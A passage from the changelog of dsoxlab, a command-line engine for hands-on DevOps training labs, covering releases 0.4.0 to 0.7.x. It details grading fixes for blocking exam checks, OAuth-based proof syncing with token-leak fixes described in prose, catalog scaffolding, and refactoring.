  `[]`, which would claim no blocking check failed, nor as `false`, which
  would claim a refusal. The distinction is settled on the test count: an
  empty list with a clean sweep is exact, an empty list with an incomplete
  count is unknown.

  The proof's `schema` stays at **1**: the fields are additive, and no shape
  of them can make a line be discarded, measured on a list, an empty list, an
  absent field, a string, an integer and a mapping.

## [0.7.1] - 2026-11-02

### Fixed

- **A refusal on a blocking check no longer blames the score.** Measured on a
  VM with 0.7.0, on an exam scoring 80 against a 75 pass mark whose only
  blocking check failed:

  ```
  ✘ A blocking check failed, so this test is refused whatever the total: …
  ✘ Exam failed: 80% of the scale, below the 75% pass mark.
  ```

  80 is not below 75. The second line attributed the refusal to the score,
  which was more than sufficient, and a learner reading it would go hunting
  for points that no amount of points can give back.

  It is the very fault this feature was written to correct, turned around: the
  engine used to say "passed" when it should refuse, then it refused and gave
  a false reason. A refusal on a blocking check now says so, states the
  percentage obtained, and does not invoke a pass mark that was cleared.

## [0.7.0] - 2026-11-02

### Added

- **A failing blocking check now refuses an exam, whatever the total.** A lab
  that assesses can declare `exam_blocking_checks`, the test names no score
  makes up for, and `submit` refuses the exam when one of them fails, naming
  it. Measured before the change, on the containers catalogue: its twelve
  exercises all announce a requirement "no total makes up for", and the engine
  had no such notion. Four checks out of five give 80, and 80 passed a 75
  threshold, so an exam whose only critical check failed was **passed**. The
  promise was written on every page and the engine said the opposite.

  The requirement is declared in the contract rather than carried by a pytest
  marker, and that is a measurement, not a preference: the engine runs pytest
  through four different paths (`resolve_pytest_cmd`), and a plugin passed with
  `-p` would only load in one of them. It would have been silently inoperative
  three times out of four.

  `validate-structure` refuses a name that matches no test, because a renamed
  test would otherwise disarm the requirement in silence, and refuses the field
  on a lab type that grades nobody, as it already does for a pass mark.

### Changed

- **`progress` no longer declares validated what `submit` refused.** Measured:
  one attempt, 0 out of 100, with the critical check failed, and
  `challenge_validated` returned true. The field read "a score exists", looking
  at neither the score, nor the threshold, nor the blocking check: submitting
  once, even scoring zero, validated the exam.

  The defect predates the blocking check and is wider than it, but it
  contradicts it head-on, and a feature another command denies is not
  delivered. An exam is now validated when ONE attempt reached its threshold
  with no blocking check failed. One attempt, and not the best by score: an 80
  with a blocking failure is not worth a 76 without, and a learner who passes
  then replays and fails has not unlearned.

  `validated` still counts ordinary labs that have a score. Those declare no
  threshold, so there is no bar to clear, and inventing one here would change
  every learner's displayed progression on a judgement nobody made.

- **The export and the proof now say what to revise.** A correct verdict that
  names nothing leaves the learner in front of "3 out of 5", and leaves the
  portal with nothing to suggest. Every attempt now records the names of the
  checks it failed, and both the JSON export and the proof pushed to the portal
  carry them, in two distinct fields: `failed_checks`, everything that failed,
  and `blocking_failed`, the subset that refuses the exam. Conflating them
  would cost the reader the hierarchy.

  **This serves every lab, not only the twelve exams.** A lab that declares no
  blocking check still names what it failed, so the 78 others stop being silent
  about what to go back to.

  The proof's `schema` stays at **1**, and that is deliberate: raising it would
  guarantee refusal by a portal that only knows 1, which is exactly the
  destructive case this module exists to avoid. A single line the portal
  discards makes it return an empty store, erasing the learner's displayed
  history with no message. The field is therefore additive, bounded to twenty
  names, and no shape of it can make a line be discarded: measured on a list, an
  empty list, an absent field, a string, an integer and a mapping.

- **The verdict is persisted, so `scores` and the JSON export no longer
  contradict `submit`.** `exam_verdict` is called at four places, and two of
  them reread history from SQLite, where the failed tests were not recorded.
  Without a column, the same attempt would have read "failed" under `submit`
  and "passed" under `scores`. The `results` table gains `blocking_failed`,
  added by an additive migration: `CREATE TABLE IF NOT EXISTS` does not touch
  an existing table, so without it every write would have raised
  `no such column` on the machine of someone who has been playing labs for
  months. A row written before this version carries no blocking failure, and
  its verdict falls back on the score alone: we do not know, and guessing would
  declare failed an attempt that never was.

- **`exam.passed` in the JSON export tells the truth.** It came from the score
  alone, so it announced as passed an exam whose critical requirement had
  failed, and that is the field consumed by whatever reads the export. The
  score itself does not move: the refusal is a verdict, not a penalty. The
  proof pushed to the portal was already right, since its `validated` means
  "every test passed and at least one played".

## [0.6.1] - 2026-10-30

### Fixed

- **`run` no longer claims that `check` saves nothing.** Its welcome panel read
  "Nothing is saved", while `check` records the score and says so
  (`check_result_saved`). A learner who trusted the panel was wrong about their
  own progress. Reported in #333, found while documenting the CLI for the
  course.

- **The demo lab and `hint` now say the same thing.** The lab's brief promised
  that `hint` announces its cost *beforehand*; the code records the cost, then
  prints the hint. The text is corrected rather than the behaviour: adding a
  confirmation would change the CLI for every caller, which is beyond an issue
  about messages, and asking for a hint is paying for it.

- **No French string carries an em dash any more.** Twenty-six did, and the
  site's style forbids it: a CLI output pasted into a page failed its
  proofreading check. Each one was replaced according to the dash's role, a
  colon where it introduced an explanation, a comma or a full stop elsewhere,
  never mechanically.

- **`hint_label` is translated.** The French file displayed
  `💡 Hint {index}/{total}`.

### Removed

- **`next_no_context`, a dead string.** It was called nowhere, and that is
  deliberate: `next` had its context guard removed on purpose, since without a
  context it proposes the first unfinished lab. The string had no use left to
  recover.

## [0.6.0] - 2026-10-28

### Added

- **`dsoxlab login`, `dsoxlab push`, `dsoxlab logout`: hand proofs over without
  a browser.** Until now a proof reached a portal by hand: `dsoxlab export`
  wrote a file, and the learner imported it in a browser. Measured on the
  portal this release targets, that gave **12 synchronized proofs for 242
  learners**, while 232 had opened a course and 141 taken a quiz. That 12 did
  not measure practice; it measured who performed an extra manual step.

  The new path is **opt-in from end to end**, and nothing is sent unless three
  things coincide: the catalog declares a `learning.sync` block, the learner has
  run `dsoxlab login`, and they type `dsoxlab push`. No `check`, no `submit`, no
  path command sends anything.

- **`learning.sync` in `meta.yml`**: the synchronisation API a catalog declares,
  with `protocol`, `api`, `issuer`, `oauth_domain`, `client_id` and
  `callback_url` **or** `callback_port`. Four public addresses and a **public**
  OAuth client id, which
  PKCE allows to use with no secret: that is why this block can live in a
  versioned repository without exposing anything. A catalog that declares
  nothing keeps working exactly as before.

- **Authorization Code + PKCE S256**, with a fallback for a machine that has no
  browser (`login --no-browser`): the URL is printed, opened elsewhere, and the
  return URL pasted back. The PKCE verifier never leaves the machine and no
  token ever passes through shell history, which is why no `--token` option
  exists.

- **Two shapes of return address, because one is not enough.**
  `callback_port` listens on a loopback and completes on its own.
  `callback_url` names a portal page that displays the code to copy back:
  slower, and **sometimes the only path**. Measured on 2026-10-28 against a
  real Cognito pool whose managed login is version 2: same client, an `https`
  return yields 302 and `http://127.0.0.1:14123/` yields **403**. Registering
  the address is therefore not enough, and the Cognito API accepts it without
  complaint. The two shapes are mutually exclusive, and a catalog declaring
  both, or neither, is told so.

- **A session is bound to the whole portal, not just its issuer.**
  The session file now carries the `api`, OAuth domain and client it was
  obtained for, and `push` refuses a session whose three fields do not match
  the current catalog. Without that, a catalog installed through `catalog add`,
  hence cloned from an arbitrary address, only had to declare the real portal's
  `issuer` alongside its own `api`: on the first `push`, and **before any
  write**, the access token went to the host of its choosing, then the refresh
  token to its `oauth_domain`. Measured on this branch before the fix. A
  session written by an earlier version lacks these fields and calls for a new
  sign-in.

- **No redirect is followed, and no response is read unbounded.**
  `urllib` follows redirects while keeping the `Authorization` header, and
  accepts an `http` target: a portal answering `302` to a `GET` sent the token
  in the clear, bypassing the URL policy that had only checked the starting
  address. Responses are now read up to 8 MB, no further.

- **The authorization code no longer reaches the log.** The local return server
  logged its request line, `code=` included, into the file `dsoxlab support`
  collects and `support --issue` publishes. Only the status is written now.

- **A merge, never an overwrite.** The account may hold attempts played on
  another machine. `push` reads, merges by the portal's own deduplication key
  (catalog, lab, attempt timestamp) and writes under condition; on a revision
  conflict it re-reads and re-merges, up to three times.

### Changed

- **`LearningDefinition` no longer claims that dsoxlab never sends anything.**
  Its docstring and the `meta.schema.json` description said so, and it was true
  of `portal_url` alone, which stays a link the learner reads and decides to
  open. What has not changed, and was the point: no token, API key,
  authorization header, webhook or command in a catalog.

### Fixed

- **A proof the portal would discard is no longer emitted.** The portal re-reads
  its store **all or nothing**: a single discarded line makes it return an
  *empty* store, so the learner's whole displayed history would vanish, with no
  message. Two ordinary cases produced such a line: a lab that is no longer in
  the catalog (renamed, moved, removed), whose `lab_type` is then `null`, and a
  `validation` lab. They are now filtered before sending, **counted**, and
  named: an attempt that will never appear on the account is said, not deduced
  from a total that does not add up.

## [0.5.5] - 2026-10-19

### Fixed

- **`dsoxlab new lab` announced one section and wrote into another.**
  `_inscrire_dans_une_section` read the name of the FIRST section, then looked
  for `labs: []` across the WHOLE rest of the file. On a catalog with several
  sections of which one was empty, the lab went into that empty one while the
  message named the first.

  It is not a filing mistake, it is a message that lied, and the position it
  spoke of IS the teaching order: `discovery/scanner.py` derives `bloc_order`
  from it, and `next` uses that. Measured on bdd-dsoxlab-training the same day:
  two labs went into a section other than the announced one, and they are
  exactly the two created while an empty section still remained.

  The search is now bounded to the first section. The defect needs TWO sections
  of which one is empty in order to show, and a single-section `meta.yml` never
  shows it, which is how it survived.

  Three tests in `tests/test_scaffold.py` hold the invariant: the announced
  section is always the one that received the lab. Two of them go red when the
  bound is removed.

- **Every Debian 13 and Ubuntu 26 provision ended with cloud-init in
  `status: error`, and no `dig` on any VM.** The packaged cloud-init templates
  for Debian and Ubuntu listed `dnsutils`, which was only a transitional
  package: it was removed from Debian 13 and Ubuntu 26, so it has no candidate
  there. cloud-init then fails its whole package module, reports the error, and
  the provision carries on and announces its hosts as ready.

  Measured on a freshly provisioned Debian 13.7 VM: `apt-cache policy dnsutils`
  answers `Candidate: (none)`, while `bind9-dnsutils` answers
  `1:9.20.29-1~deb13u1`. The other packages on the list were installed, so the
  damage is bounded to `dig` and `nslookup` being absent, plus an error message
  printed on every provision. A message one learns to ignore protects nobody,
  and the next removed package would hide behind the same noise.

  `bind9-dnsutils` has existed since Debian 11 and Ubuntu 21.04, so it also
  covers the older distributions the contract declares (`debian12`,
  `ubuntu22`).

  `tests/test_cloud_init_templates.py` now refuses a known-removed transitional
  package in any packaged cloud-init, and requires a DNS resolution tool in the
  Debian and Ubuntu ones. It is a lint, not a measurement: nothing here queries
  a mirror, so it only says that no package known to have disappeared is
  listed. The list gains a name each time a provision names one, which is how
  this one was found.

## [0.5.4] - 2026-10-19

### Fixed

- **A solution file whose extension was not on a list of six was never even
  opened.** `validate_solutions_encrypted` kept an allow-list (`.yaml`,
  `.yml`, `.sh`, `.py`, `.bash`, `.txt`), so a `solution/Dockerfile`, a
  `main.tf`, a `Makefile` or a `reponses.json` went through in silence and the
  check concluded green without having looked at them. It is the same fault
  the function's own docstring already records one level up, where it only
  looked at one of the two solution layouts and reported green on four
  catalogues holding 71 plaintext files.

  The filter is now a deny-list: every text file is checked, except what is
  written to be read (`.md` and friends) and binaries, which reveal no answer
  by being opened and would gain nothing from encryption. An allow-list of
  languages is always behind what the labs actually use.

  Measured on the 22 catalogues before being enforced: exactly one real case
  surfaces, a `solution/Dockerfile` in a catalogue that does not declare its
  solutions as plaintext. The three catalogues that do declare it stay exempt,
  so there is no false alarm.

### Added

- **A passing score on a lab that does not assess is now refused.** Four labs
  of a catalog served as the exam closing a curriculum level while being
  declared `lab_type: lab`; the mismatch only surfaced downstream, in the site
  that lays out those levels. That particular case cannot be caught upstream:
  nothing in a `lab.yaml` states that a lab closes a level, so the check that
  found it belongs where the declaration lives. The audit did however reveal a
  contradiction the catalog carries on its own and that nothing checked:
  `exam_passing_score` on a form that does not assess. The engine renders the
  verdict `submit` displays, while everything that sorts labs by form files it
  among the exercises, and the two readings of one file diverge without either
  failing. Measured on the 424 labs of 22 catalogs before being enforced: the
  21 labs declaring a score are all a `challenge` or a `capstone`, so the
  invariant was already held and no catalog owes anything. The message names
  the way out, not just the fault, so the check is not worked around by
  dropping the field.

## [0.5.3] - 2026-10-17

### Fixed

- **The `.gitignore` of a new catalog covers no Python artefact.** Measured on
  seven freshly created catalogs: `__pycache__/`, `.pytest_cache/` and `.venv/`
  showed up as untracked from the first test run, because the template only
  covered progress files, the private key and the working directories. A
  cluttered `git status` is how real changes get missed. Six patterns added.

- **The whitespace hooks were rewriting `LICENSE`.** `end-of-file-fixer`
  stripped its final newline on every run: on the same seven catalogs,
  `git status` showed `M LICENSE` with no human having touched it. A licence
  text is recognised character for character, which is how GitHub identifies
  it, so both hooks now exclude it. The same defect had been fixed in this
  repository earlier the same day, for the packaged licence templates.

- **A new catalog did not check its lockfile.** The thirteen established
  repositories all carry the `uv lock --check` hook; the socle produced none.
  A lockfile that drifts from its `pyproject.toml` no longer locks anything,
  and it is the file vulnerability scanners read.

  The socle cannot produce a lockfile, since resolving one needs the network.
  The hook therefore ships with its instruction, and `new catalog` now names
  `uv lock` as the first step, in both languages.

### Added

- **Three ratchets.** `tests/test_socle_du_catalogue.py` now checks that the
  `.gitignore` covers the tool artefacts, that neither whitespace hook touches
  `LICENSE`, and that the lockfile is checked on commit with its instruction
  spelled out. Proved by three mutations, each caught, and by behaviour: a
  catalog created with this branch shows **zero** untracked file after a test
  run and **zero** modified file after the whitespace hooks.

## [0.5.2] - 2026-10-17

### Fixed

- **The socle no longer runs the engine without a version bound.** Seven freshly
  created catalogs revealed it on 2026-10-17: their CI carried
  `uv tool install dsoxlab` and their pre-commit
  `entry: dsoxlab validate-structure`. The second is the worse of the two, since
  it uses the `dsoxlab` on `PATH`, that is whatever happens to sit on the
  contributor's machine. The twelve established catalogs had been aligned on a
  common bound the very same day, so every new catalog was born carrying the
  debt that had just been paid off, in a form the fix did not even cover.

  Both now declare `dsoxlab>=<version that wrote the catalog>`. That is the only
  bound one can assert without analysing the content: a socle produced by 0.5.2
  assumes at least 0.5.2. A value frozen in the template would go stale with the
  first contract that gains a field, which is precisely what is being fixed.

  The `uv tool install dsoxlab` lines of the READMEs and CONTRIBUTING files stay
  unbounded on purpose: they address a learner, who should take the latest
  version. They are instructions, not calls.

- **`scripts/gen-catalogues.py --mesurer` names what it leaves out.** It answered
  « manifeste en accord avec le disque (12 catalogues) » while the disk held
  **nineteen**: a single line, `if labs:`, skipped every catalog without labs in
  silence. The filter is defensible, since `dsoxlab catalog list` has nothing to
  offer from an empty catalog; the message was not, since it claimed agreement
  having discarded a third of the disk.

  A second defect hid behind the first: a catalog listed in the manifest that
  dropped to zero labs was reported as « introuvable sur le disque : vérifie
  qu'il n'a pas été renommé », sending the reader after a rename that never
  happened.

### Added

- **A ratchet for each.** `tests/test_socle_du_catalogue.py` rejects any
  unbounded engine call in what the socle *executes*, and checks that the bound
  equals the engine version rather than a frozen value. Comments that quote
  `uvx dsoxlab` to explain why it is not used are exempt, otherwise the
  justification could not be written. Proved by three mutations, each caught,
  two of them the exact defects observed on the seven new catalogs.

## [0.5.1] - 2026-10-17

### Added

- **`new catalog` produces the publishing chain, not just a CI.** A catalog it
  created carried **one** workflow, `ci.yml`. No `release.yml`, no
  `attester.yml`, no `RELEASING.md`: it had no way to publish at all. Measured
  on 2026-10-17, four catalogs had to receive these files by hand, copied from a
  sibling repository, and **the copy failed**: the `release.yml` of the source
  repository packaged `meta.fr.yml` and `curriculums.yml`, absent from the
  target, so `tar` exited 2 under `set -euo pipefail` and the first tag of one
  catalog published nothing. The « Cannot stat » message was lost in the middle
  of a build job.

  The socle now produces `.github/workflows/release.yml`,
  `.github/workflows/attester.yml`, `RELEASING.md` and `RELEASING.fr.md`. The
  bundle distinguishes **required** paths from **optional** ones: a missing
  required path is still an error, and the message names it rather than letting
  `tar` speak from the middle of its list; a missing optional path is nothing.
  `curriculums.yml` is a certification syllabus, `mise.toml` and
  `validation-labs.json` are tooling, `scripts` and `uv.lock` do not exist yet
  in a catalog that has just been created.

### Fixed

- **The ratchet that keeps the debt from coming back.**
  `tests/test_socle_du_catalogue.py` now reads the `REQUIRED` array of the
  produced `release.yml` and checks that **every** path in it exists in a
  freshly created catalog. It also checks that the workflow triggers on a tag,
  that it calls `attester.yml` rather than attesting from the build job (which
  is what SLSA Build Level 3 requires), and that no path is both required and
  optional. Proved by three mutations, each caught.

  Without it, the debt returns with the first path added to the bundle and not
  to the socle.

## [0.5.0] - 2026-10-17

### Added

- **`new catalog` produces a whole catalog, not a seed.** It wrote **two**
  files, `meta.yml` and `.gitignore`. Everything else — README, governance,
  tooling, continuous integration — was therefore built by hand twelve times,
  and twelve times differently. Measured at the root of the twelve catalogs
  before writing this:

  ```
  invariant (12/12) : .gitignore, LICENSE, README.md, README.fr.md,
                      conftest.py, labs/, meta.yml, pyproject.toml, scripts/
  drift (10-11/12)  : .github/, .pre-commit-config.yaml, tests/, CHANGELOG,
                      CODE_OF_CONDUCT, CONTRIBUTING, SECURITY
  the last two      : 14 and 19 entries, against 28 to 43 for the other ten
  ```

  And on the READMEs: 1 931 bytes without a single level-2 heading on one side,
  33 000 on the other. A generator that only produces the seed lets that drift
  recreate itself with every catalog.

  It now writes **twenty** files, and the result passes `validate-structure`
  and its own guardrails **without a single edit**. The README carries the
  fourteen sections of the reference structure in both languages, and seven of
  those fourteen describe dsoxlab rather than the domain, so they are
  identical in every catalog. The other seven carry an explicit "TO FILL IN".

- **`new lab` produces a bilingual lab, and registers it in a section.** Three
  defects, all caught by the guardrails `new catalog` now produces, which is
  exactly what they are for: the lab was in **no** section of `meta.yml`, so
  `next` had no place for it in the progression; it had **no French version**,
  so a lab created by the tool was immediately non-compliant with the project's
  bilingual rule; and its `README.md` and `scenario.md` templates were written
  **in French**, where the convention reserves the unsuffixed file for English.

- **`repo.solutions`** in `meta.yml`, `encrypted` (the default) or `plaintext`.
  See below.

### Fixed

- **The solution check looked at one layout out of two.**
  `validators/content.py` only read `solution/<lab path>` at the **root** of
  the repository. Four catalogs keep their answers **inside** the lab,
  `labs/<lab>/solution/`, and the check therefore passed green on them
  **without having looked**: 58 clear-text files in one, 11 in another, 1 in
  two more. A check that could not look never concludes green.

  It now reads both layouts. And because in two of those catalogs the clear
  text is **deliberate** — the labs are chained, each one's starting point *is*
  the previous one's solution, so the file has to be copyable as a fixture —
  the contract gains `repo.solutions: plaintext` to say so. An unknown value
  falls back to `encrypted`: a check does not relax on a typo.

- **`templates/catalogues.yml` announced six catalogs out of twelve.** That
  manifest is what `dsoxlab catalog list` shows a learner, and its own header
  already recorded the same failure for 2026-10-10 (three announced, six
  existing). It happened again, because a list kept by hand goes stale and
  nothing measured it. The six missing ones are added, each confronted with the
  GitHub API first, and two controls now hold the list: one compares the README
  to the manifest and runs in CI, the other compares the manifest to the
  **disk** and can only run where the catalogs are cloned. Without them it
  abstains instead of concluding.

## [0.4.1] - 2026-10-17

### Fixed

- **A fully skipped test suite claimed success, scored 0, and recorded that 0.**
  Found the day after 0.4.0 shipped, by the session re-attesting the site's
  labs, on a `check` whose five tests had all skipped:

  ```json
  "ok": true, "passed": 0, "total": 5, "score": 0, "recorded": true
  ```

  followed by `All tests passed.` The engine concluded three times, in two
  opposite directions: it announced success, because `ok` echoed pytest's exit
  code, and pytest exits 0 when everything skips; it scored 0; and it wrote
  that 0 into the learner's history. An automated reader had to choose between
  `ok: true` and `score: 0`, which contradict each other, and a learner read
  "All tests passed" under a "0 / 100".

  The exit code says the same thing in both modes. The first pass only closed
  the human path, because the machine path returns earlier and its exit
  condition was `not result.ok`: true of a failure, false of a fully skipped
  suite. The same run therefore exited 0 under `--json` and 1 without it, which
  is the very double conclusion this fix is about. `ok` cannot serve as the
  verdict anywhere, `--json` included.

  The notion already existed, `a_mesure()`, with a single place deciding. Its
  implementation was what was wrong: `total > 0` is true for five skipped
  tests, because the total counts them. **Measuring means running.** A fully
  skipped run is now neither a pass nor a failure: nothing is recorded, the
  message says so and names the usual cause (the lab was never started), and
  `check` exits non-zero instead of borrowing the success line.

  The machine output gains `skipped` and `status` (`passed`, `failed`,
  `not_measured`). `ok` is unchanged, because it is a public contract: it still
  means "no test failed", which is true of a skipped suite. `status` is what
  settles it, and `recorded` says whether the score means anything. A harness
  that stopped at `ok` was scoring 0 on labs nobody had played.

## [0.4.0] - 2026-10-16

### Added

- **`instructor audit` now measures whether a bilingual message can RUN.**
  A catalog showed 93 bilingual messages out of 93, and all 93 raised a
  `NameError`: the `message` name had landed in a `noqa` comment instead of
  the import, because a corrector split that line on its commas. Three other
  catalogs carried a local variable of the same name, which hides the helper
  for the whole function. In both cases the form is right, the file imports,
  pytest collects it, and the learner is the first to find out, as a Python
  traceback instead of the message. The count is reported as
  `assertions.unreachable_helper` in `--json`, and as a warning on the
  console, never inside the progress line: a bilingual message that raises is
  not a translated message. `ruff F823` catches only the call placed BEFORE
  the assignment; four assertions of a kubernetes lab called the helper after
  it, which ruff accepts and Python rejects.
- **Three quality gates, as ratchets rather than thresholds.**
  `scripts/complexite.py` measures what `ruff C901` cannot see: cognitive
  complexity, nesting depth and length. Measured on `cli/_barres.py`,
  `_run_ansible_with_progress` scores a cyclomatic complexity of **1** for
  91 lines and three nested closures, and a cognitive complexity of 54.
  `scripts/code-mort.py` names symbols with no caller, knowing about Typer
  decorators and pytest fixtures, which is why it can fail a commit where
  vulture (108 lines, ~80 of them structural false positives) could not.
  Both compare against a frozen record under `scripts/*-reference.json` that
  can only go down, and run as pre-commit hooks.
- **`scripts/complexite-ecran.py`: the complexity of what the learner sees.**
  Runs real commands at 80, 100, 120 and 160 columns and measures height,
  truncations, table columns, suggested commands, jargon, raw tool output,
  minimum readable width, and dead ends. Runs on push.

### Changed

- **The last two functions brought under the threshold.**
  `_apply_translation` (28 cognitive complexity, 49 lines) becomes **3** and
  19 lines: read the translation, override the repo, override the sections.
  `build_progress` (28, 49 lines) becomes **2** and 13 lines, a block's
  summary and its average each getting their own function. Apart from
  `run_playbook`, whose complexity the audit established as necessary, the
  repository now carries only deliberate complexity: **20 blocks** above a
  threshold, down from 33 at the start of this batch.
- **Empty table cells carried an em dash**, which the rendering rules forbid
  and nobody types. They show a middle dot.

- **The contract parser reads in pieces.** `LabDefinition.from_yaml` ran 156
  lines with 31 cognitive complexity and five levels of nesting: loading,
  translation merge, targets, services, runtime and field copying, all in one.
  Five named functions later, the method drops to **1** and **66 lines**. The
  six catalogs' 374 `lab.yaml` files were re-read afterwards, in English and
  French: none disappears, the gap is zero everywhere.
  The check that confronts the JSON schema with the parser had to be widened
  to the module's functions: limited to the method, it would have stayed green
  while measuring nothing, which is worse than deleting it. It now also covers
  reading `meta.<lang>.yml`.

- **The diagnosis sorts without deciding in bulk.** `collect_checks` chained
  six families of checks in a single 139-line function with 43 cognitive
  complexity, recomputing along the way the four facts the whole
  required/informational split depends on. Those facts are now an object and
  each family a function: the function drops to **5** and **41 lines**.
  Rendering was compared character by character on `ansible-training`, and the
  agnosticism counter-example replayed: `terraform-training`, with no `infra:`
  block, still sorts hypervisors and outbound access as informational.
- **A `course.yaml` translation moved out of the loader.**
  `CourseManifest.load` merged overrides five levels deep, 31 cognitive
  complexity in 39 lines: **4** and **19 lines** now. Seven tests cover that
  path, which no catalog exercises today, including the invariant that
  matters: sections are paired by `id`, never by position, otherwise a partial
  translation lands its title on the wrong section at the first addition.

- **Two screens reworked for what they actually show.** The `check` verdict
  put the score third, drew a green bar next to a red score, and spent one line
  in three on "Hints: none". It now fits in three lines, score first, one colour
  per state, and the hints line shows only when there are hints. The `run`
  welcome, a learner's very first screen, listed its commands as sentences:
  they wrapped mid-item and the remainder restarted at the margin, looking like
  another entry. It is a two-column grid now, 13 lines instead of 18, and its
  border goes from yellow to cyan, yellow being the warning colour everywhere
  else.

- **`use` no longer reads `meta.yml` itself.** The command parsed the file by
  hand, derived providers and sections, applied three refusal rules then wrote
  the context: 103 lines and 44 cognitive complexity, none of it reachable
  without going through the CLI. Reading and refusals now live in
  `services/contexte_service.py`; the command drops to **14** and **59
  lines**, and the "nothing to set, so clear" path, written twice identically,
  is written once. Seventeen tests cover the three traps and, above all, their
  counter-cases: a section may share a provider's name, `linux/l2` validates
  the section and not the level, and a repo with no `sections` block filters
  nothing.

- **`start` announces the steps, it no longer contains them.** The command
  was a chain of `elif` on the step key, each branch doing real work: 85 lines,
  54 cognitive complexity, seven levels of nesting. Each step is now a
  function, the dispatch a table, and the "this step failed, here is how to
  replay it" message is hoisted to one place instead of being rewritten in
  three branches out of four, where a new step would have forgotten it. The
  command drops to **7** cognitive complexity and **45 lines**.

- **`doctor` no longer decides what it repairs.** The command ran 121 lines
  and 56 cognitive complexity: it split fixes between those it names and those
  it runs, checked `sudo` preconditions, drove the cascade, classified each
  outcome, then re-judged everything for `--strict`, which it called from five
  places. All of that now lives in `services/remediation.py`, where the runner
  is injectable; the command drops to **10** cognitive complexity and **50
  lines**, with a single exit. Fifteen new tests describe what none could
  reach: a missing terminal and a missing `sudo` refuse the cascade **before**
  the first fix, a failure midway does not stop it, and a failed fix no longer
  announces "effective after a reboot".

- **`infra status` measures without displaying.** The command ran 205 lines
  with a cognitive complexity of 61: it built the inventory, probed each host,
  queried the hypervisor through three `nonlocal` variables, diagnosed, then
  produced two outputs. Measurement now lives in
  `services/infra_state_service.py`, where the network probe is injectable, and
  the diagnosis sentence in `reporting`: the command drops to **16** cognitive
  complexity and **79 lines**. The hypervisor's lazy query is preserved, and
  its state (queryable, error) stays readable by callers, so they can tell
  "no domain" from "nothing answered".
  Ten new tests characterise the `--json` document, which was only covered on
  its richest part: `provider`, `summary`, the per-host field list and the exit
  codes were held by nothing. Terminal rendering was compared stream by stream
  against 0.3.5 on a simulated infrastructure, two silent hosts of which one
  stopped domain and one missing domain: identical, exit code included.

- **`validate-structure` is no longer the most complex function here.** It ran
  280 lines for a cyclomatic complexity of 53 and a cognitive one of 65: eleven
  families of checks chained together, the machine document built along the
  way, the verdict decided en route, and the same three-instruction pattern
  **repeated seven times**. The checks now live in
  `services/validation_service.py`, behind a table that is iterated over; the
  command drops to **4** cognitive complexity and **39 lines**, and a catalog
  CI can call validation from Python instead of parsing a subprocess's output.
  Both outputs now read the **same** report: nothing can report a finding to
  the terminal that the document omits.
  The `--json` document is unchanged, verified byte for byte across the five
  catalogs and against a catalog built to trigger six families of findings.
  That comparison still missed two display regressions, caught by eye: the
  `meta.yml` section repeated the contract findings, and structure findings had
  vanished from the screen while remaining in the document. A finding therefore
  carries its display section as well as its family, and 17 tests hold the lot.

- **Progress bars no longer carry event parsing.** For each piloted tool,
  `cli/_barres.py` held a function that read ansible-runner or `terraform -json`
  events, kept progress state in a closure-captured `dict`, and called Rich.
  Measured: cognitive complexity of **54** and **77**, nesting depth 7 and 8,
  and a cyclomatic complexity of **1** on the worse of the two, which made it
  invisible to `ruff C901`. Module coverage: **19 %**, the lowest in the
  repository, because you cannot test a closure without standing up a terminal.
  Parsing and state now live in `reporting/evenements.py`, where a tracker is an
  object returning `Avancement` values: both functions drop to **0** cognitive
  complexity and 13 and 10 lines, `_barres.py` rises to **81 %** coverage and
  the new module to **95 %**, with 28 tests that had no way of existing before.
  A tracker no longer decides any colour: it returns a meaning (`ok`, `echec`),
  and styling lives in one place. Rendering verified unchanged against a real
  playbook over a local connection.

- **`dsoxlab instructor audit`: what a learner will not work out alone.**
  `validate-structure` answers "does this catalog follow the contract?"; this
  one answers "can a learner do the work with what they are given?". The
  checklist comes from reading labs as a learner would, across six catalogs:
  `linux` (86), `terraform` (91) and `kubernetes` (64) give everything needed,
  while `ansible` has **39 labs** where most assertions carry no message, 231
  silent assertions out of 302. Assertions are read from the syntax tree rather
  than by regex, which required the message to start on the `assert` line and
  so counted as silent some that spoke. A test file that does not compile is no
  longer "zero assertions" but a named gap: `pytest` will trip on it too.
  The checklist looks for the brief **wherever it is written**. The contract
  does not require `challenge/README.md`, and `kubernetes` writes its brief in
  `scenario.md`: a rule reading only the former would have declared "no
  mission" on all 64 of its labs. There is no "mission missing" finding, since
  nothing mechanical tells a document that states work from one that explains a
  notion; complete silence is still reported, as "no course".
  It also counts assertion messages carrying **both languages**
  (`assertions.both_languages` in `--json`). Everything else in a catalog is
  bilingual: duplicated files where that is possible, `text_en` / `text_fr`
  keys in `hints.yaml` where it is not. The six catalogs' 4,284 assertion
  messages are the last single-language text an English-speaking learner meets.
  `--export` writes a dossier gathering each lab's course, mission and tests:
  teaching relevance cannot be measured, but it can be reviewed, and what
  needed reading was spread over four files per lab.
- **`course` splits the course even without a `course.yaml`.** No catalog ships
  that file (0 of 310 labs), so `course` printed `scenario.md` + `README.md` in
  one block: a median of 363 lines on `linux`, up to 1,080. The split is now
  inferred from the headings the documents already carry, and its level is
  chosen per document, because it cannot be fixed: `ansible` uses fifteen
  level-2 headings per lab, `linux` uses two and hides its course under seven
  level-3 ones. Measured result: 4 to 16 sections per lab, and the first
  section of a `linux` lab drops from 400 lines to 70. `course.yaml` keeps
  priority, `--all` restores the single block, and an inferred table of
  contents says so.

- **`list-labs` fits the terminal it has.** Its eight columns needed 160
  columns to avoid truncating; at 80 (a terminal opened without resizing, a
  tmux split in two) six of them collapsed to a single letter and the render
  counted **104 truncations**. Widths are now **measured on the labs being
  shown**, columns are added by usefulness as long as they fit, and `--long`
  forces all eight. The identifier is never clipped, the level (`l1`…`l4`) is
  reserved alongside the title and the score, and a column holding the same
  value everywhere is dropped: on `python-dsoxlab-training`, showing `type`,
  which is "lab" for all seven labs, cost the title sixteen wrapped lines.
  104 truncations become 0.
- **`check` no longer dumps pytest's raw output.** It lists the failing test
  names and the assertion message their author wrote, which carries the repair
  step; the expression reconstruction pytest adds (`assert False`,
  `+ where …`) stays behind `-v` and in `--json`. 75 lines become 29.

- **A newcomer's journey now holds end to end.** Played for real, typing only
  what the previous screen offered, it broke at the third command: `dsoxlab
  demo` printed a ninety-character path and a `cd` on its own line, after which
  `course`, `check` and `hint` all three failed with "Lab not found", without
  saying it was a matter of directory. `demo` now marks its demonstration
  **active**, as `catalog add` has always done, and the active-catalog pointer
  accepts a path as well as an identifier. In the same pass: `next` no longer
  refuses when no section is active (it was the very command `catalog add`
  suggests), the welcome screen no longer claims "no catalog" while holding an
